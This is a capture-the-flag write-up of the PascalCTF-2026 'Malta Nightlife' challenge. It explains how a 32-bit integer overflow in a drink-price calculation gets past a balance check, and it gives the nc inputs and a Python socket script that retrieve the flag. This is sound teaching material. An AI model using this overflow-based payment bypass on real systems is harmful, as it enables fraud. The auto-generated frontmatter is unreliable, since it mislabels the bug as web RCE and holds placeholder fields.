---
title: "Malta Nightlife – Writeup"
contest: "PascalCTF-2026"
year: "2026"
difficulty: "medium"
vuln_type: "web_rce"
tags:
  - "PWN"
attack_chain: "nc malta.ctf.pascalctf.it 9001 → c → Asks the user to select a drink."
key_payload: "|"
one_liner: "Malta Nightlife – Writeup"
lesson: "|"
quality: "medium"
full_path: "PascalCTF-2026-Malta Nightlife – Writeup.full.md"
meta_path: "PascalCTF-2026-Malta Nightlife – Writeup.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Malta Nightlife – Writeup"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 9
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/MaaSecLab/CTF-Writeups/blob/main/PascalCTF-2026/PWN/Malta Nightlife/writeup.md"
wp_author: "MaaSecLab"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（MaaSecLab-CTF-Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: MaaSecLab-CTF-Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Malta Nightlife – Writeup

# Malta Nightlife – Writeup

**Category:** PWN  
**Challenge name:** Malta Nightlife  
**Difficulty:** Easy  
**Service:**  
```
nc malta.ctf.pascalctf.it 9001
```

---

## Description

The challenge simulates a drink bar system where users can purchase drinks using a virtual balance.  
We start with a balance of **100** and can choose from 10 different drinks.  

One special drink called **"Secret challenge"** costs **1,000,000,000** and prints the secret recipe, which is the flag.

Goal: retrieve the flag.

---

## Analysis

The program performs the following operations:

1. Asks the user to select a drink.
2. Asks for the quantity.
3. Computes the total cost as:
   ```c
   total_cost = price * quantity;
   ```
4. Checks if the balance is sufficient:
   ```c
   if (balance >= total_cost) {
       balance -= total_cost;
       printf("Secret recipe: %s", getenv("FLAG"));
   }
   ```

The vulnerability lies in the multiplication of `price * quantity`, which is done using a **32-bit signed integer**.  
If this multiplication overflows, the resulting value becomes negative.

Since the program compares `balance >= total_cost` using signed integers, a negative `total_cost` will always satisfy the condition, allowing us to buy an item even if we do not have enough money.

---

## Exploitation

The expensive drink costs:
```
1,000,000,000
```

If we choose a quantity of:
```
3
```

The multiplication becomes:
```
1,000,000,000 * 3 = 3,000,000,000
```

This exceeds the maximum value of a 32-bit signed integer (2,147,483,647) and overflows into a **negative number**.

As a result:
- The balance check passes
- The program subtracts a negative number (effectively adding money)
- The flag is printed

---

## Exploit Steps

Connect to the service:
```bash
nc malta.ctf.pascalctf.it 9001
```

Then input:
```
10
3
```

Where:
- `10` = Secret challenge drink
- `3` = quantity that triggers integer overflow

---

## Proof of Concept (Python)

```python
import socket

HOST = "malta.ctf.pascalctf.it"
PORT = 9001

s = socket.create_connection((HOST, PORT))

s.recv(4096)
s.sendall(b"10\n")
s.recv(4096)
s.sendall(b"3\n")

print(s.recv(4096).decode())
s.close()
```

---

## Conclusion

This challenge demonstrates a classic **integer overflow vulnerability** in price calculation logic.  
By exploiting signed integer overflow, we bypass the balance check and force the program to reveal the flag.

---

